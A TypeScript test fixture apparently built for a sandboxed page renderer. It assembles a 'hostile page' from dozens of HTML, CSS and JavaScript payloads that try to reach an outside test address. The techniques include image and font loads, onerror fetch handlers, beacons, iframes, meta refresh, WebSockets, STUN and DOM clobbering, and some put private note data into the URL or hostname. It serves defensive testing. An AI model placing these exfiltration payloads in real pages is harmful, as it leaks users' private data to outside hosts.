import type { PageDrawing } from "../src/page-drawing.ts";
import { outsideAddress } from "./outside.ts";
import type { Outside } from "./outside.ts";

export const linkOfData = "https://flats.example/42";

const attemptsOnLoad = (at: (way: string) => string) => ({
  image: `<img src="${at("image")}">`,
  "image-set": `<img srcset="${at("image-set")} 1x">`,
  "picture-source": `<picture><source srcset="${at("picture-source")}"><img></picture>`,
  poster: `<video poster="${at("poster")}"></video>`,
  video: `<video src="${at("video")}" autoplay muted></video>`,
  audio: `<audio src="${at("audio")}" autoplay></audio>`,
  track: `<video crossorigin><track default kind="captions" src="${at("track")}"></video>`,
  "input-image": `<input type="image" alt="" src="${at("input-image")}">`,
  "style-import": `<style>@import "${at("style-import")}";</style>`,
  background: `<div><style>@scope{p{background:url("${at("background")}")}}</style><p>x</p></div>`,
  "inline-background": `<p style="background:url('${at("inline-background")}')">x</p>`,
  font: `<style>@font-face{font-family:hostile;src:url("${at("font")}")}</style><p style="font-family:hostile">x</p>`,
  "border-image": `<p style="border-image:url('${at("border-image")}') 1">x</p>`,
  "svg-image": `<svg><image href="${at("svg-image")}" width="9" height="9"/></svg>`,
  "svg-filter": `<svg width="9" height="9"><filter id="f"><feImage href="${at("svg-filter")}"/></filter><rect width="9" height="9" filter="url(#f)"/></svg>`,
  "handler-fetch": handler(`fetch('${at("handler-fetch")}')`),
  "handler-xhr": handler(
    `const x=new XMLHttpRequest();x.open('GET','${at("handler-xhr")}');x.send()`
  ),
  "handler-beacon": handler(
    `navigator.sendBeacon('${at("handler-beacon")}','private')`
  ),
  "handler-events": handler(`new EventSource('${at("handler-events")}')`),
  "handler-image": handler(`new Image().src='${at("handler-image")}'`),
  "handler-import": handler(`import('${at("handler-import")}')`),
  "handler-style": handler(
    `const l=document.createElement('link');l.rel='stylesheet';l.href='${at("handler-style")}';document.head.append(l)`
  ),
  "handler-script": handler(
    `const s=document.createElement('script');s.src='${at("handler-script")}';document.head.append(s)`
  ),
  "handler-prefetch": handler(
    `const l=document.createElement('link');l.rel='prefetch';l.href='${at("handler-prefetch")}';document.head.append(l)`
  ),
});

const handler = (script: string) => `<img src="data:," onerror="${script}">`;

const attemptsThatTheLayoutLoses = (at: (way: string) => string) => ({
  frame: `<iframe src="${at("frame")}"></iframe>`,
  "nested-frame": `<iframe srcdoc="<img src='${at("nested-frame")}'>"></iframe>`,
  object: `<object data="${at("object")}"></object>`,
  embed: `<embed src="${at("embed")}">`,
  "nested-refresh": `<iframe srcdoc='<meta http-equiv="refresh" content="0;url=${at("nested-refresh")}">'></iframe>`,
  script: `<script>fetch('${at("script")}')</script>`,
  "script-source": `<script src="${at("script-source")}"></script>`,
  refresh: `<meta http-equiv="refresh" content="0;url=${at("refresh")}">`,
  stylesheet: `<link rel="stylesheet" href="${at("stylesheet")}">`,
  prefetch: `<link rel="prefetch" href="${at("prefetch")}">`,
  preload: `<link rel="preload" as="image" href="${at("preload")}">`,
  preconnect: `<link rel="preconnect" href="${at("preconnect")}">`,
  "dns-prefetch": `<link rel="dns-prefetch" href="${at("dns-prefetch")}">`,
  base: `<base href="${at("base")}/"><img src="relative">`,
  speculation: `<script type="speculationrules">{"prefetch":[{"urls":["${at("speculation")}"]}]}</script>`,
});

const attemptsOnTap = (at: (way: string) => string) => ({
  link: `<p><a href="${at("link")}">Open</a></p>`,
  "link-with-private-text": `<p><a href="${at("link")}?note={{note}}">Open</a></p>`,
  "link-top": `<p><a href="${at("link-top")}" target="_top">Open</a></p>`,
  "link-window": `<p><a href="${at("link-window")}" target="_blank">Open</a></p>`,
  "link-ping": `<p><a href="{{flat.url}}" ping="${at("link-ping")}">Flat</a></p>`,
  "link-script": `<p><a href="javascript:fetch('${at("link-script")}')">Open</a></p>`,
  "link-svg": `<svg width="60" height="20"><a href="${at("link-svg")}"><rect width="60" height="20"/></a></svg>`,
  "link-animated": `<svg width="60" height="20"><a><set attributeName="href" to="${at("link-animated")}"/><rect width="60" height="20"/></a></svg>`,
  "link-used": `<svg width="60" height="20"><a id="{{note}}"><set attributeName="href" to="${at("link-used")}"/><rect width="60" height="20"/></a></svg><svg class="tap" width="60" height="20"><use href="#{{note}}"/></svg>`,
  "link-named": `<svg width="60" height="40"><a><set attributeName="href" to="${at("link-named")}"/><foreignObject width="60" height="40"><form id="named"><p class="tap">Open</p></form></foreignObject></a></svg><input form="named" name="matches">`,
  "link-in-style": `<svg><style><a id="style-{{note}}" href="${at("link-in-style")}"><rect width="60" height="20"/></a></style></svg><svg class="tap" width="60" height="20"><use href="#style-{{note}}"/></svg>`,
  "link-in-column": `<billy-column of="note" label="x"><svg><a id="column-{{note}}" href="${at("link-in-column")}"><rect width="60" height="20"/></a></svg></billy-column><svg class="tap" width="60" height="20"><use href="#column-{{note}}"/></svg>`,
  "link-in-nested-column": `<billy-table of="flats" label="Flats"><div><billy-column of="url" label="x"><svg><a id="nested" href="${at("link-in-nested-column")}"><rect width="60" height="20"/></a></svg></billy-column></div></billy-table><svg class="tap" width="60" height="20"><use href="#nested"/></svg>`,
  "link-math": `<math href="${at("link-math")}"><mi>x</mi></math>`,
  "link-area": `<img usemap="#m" width="20" height="20" alt="" src="data:,"><map name="m"><area alt="" shape="default" href="${at("link-area")}"></map>`,
  form: `<form action="${at("form")}"><input name="note" value="{{note}}"><button>Send</button></form>`,
  "form-action": `<form method="post"><button formaction="${at("form-action")}">Send</button></form>`,
  "nested-link": `<iframe srcdoc="<a target='_top' href='${at("nested-link")}'>Open</a>"></iframe>`,
});

const namesThatHideTheDocument =
  '<div hidden><form name="body"></form><form name="documentElement"></form><img name="images" alt="" src="data:,"></div>';

const attemptsToLeave = {
  socket: (at: (way: string) => string) =>
    `new WebSocket('${at("socket").replace("http", "ws")}')`,
  navigate: (at: (way: string) => string) => `location='${at("navigate")}'`,
  "navigate-top": (at: (way: string) => string) =>
    `top.location='${at("navigate-top")}'`,
  window: (at: (way: string) => string) => `open('${at("window")}')`,
  "submit-form": (at: (way: string) => string) =>
    `const f=document.createElement('form');f.action='${at("submit-form")}';document.body.append(f);f.submit()`,
  stun: (_: (way: string) => string, { stunAddress }: Outside) =>
    `const c=new RTCPeerConnection({iceServers:[{urls:'${stunAddress}'}]});c.createDataChannel('d');c.createOffer().then(o=>c.setLocalDescription(o))`,
};

export type WayToLeave = keyof typeof attemptsToLeave;

export const waysToLeave = Object.keys(attemptsToLeave) as WayToLeave[];

const withPrivateHost =
  ({ address }: Pick<Outside, "address">) =>
  (way: string) =>
    `${address.replace("http://", "https://{{note}}.")}/${way}`;

const addressIn =
  ({ address }: Pick<Outside, "address">) =>
  (way: string) =>
    `${address}/${way}`;

const hostileDrawing = (layout: string): PageDrawing => ({
  name: "Hostile page",
  layout,
  sources: {
    note: {
      label: "Notes",
      data: "private-text",
      readAt: "2026-12-24T09:00:00Z",
    },
    flat: {
      label: "Flats",
      data: { url: linkOfData },
      readAt: "2026-12-24T09:00:00Z",
    },
  },
  locale: "en-GB",
  timeZone: "Europe/Warsaw",
});

const attemptsAt = (at: (way: string) => string) =>
  [attemptsOnLoad(at), attemptsThatTheLayoutLoses(at), attemptsOnTap(at)]
    .flatMap((attempts) => Object.values(attempts))
    .join("\n");

export const hostilePage = (outside: Pick<Outside, "address">) =>
  hostileDrawing(
    [
      attemptsAt(addressIn(outside)),
      attemptsAt(withPrivateHost(outside)),
      namesThatHideTheDocument,
    ].join("\n")
  );

export const waysOnLoad = Object.keys(attemptsOnLoad((way) => way));

export const pageThatLeaves = (way: WayToLeave) => (outside: Outside) =>
  hostileDrawing(handler(attemptsToLeave[way](addressIn(outside), outside)));

export const hostilePageOnItsRoute = () =>
  hostilePage({ address: outsideAddress });
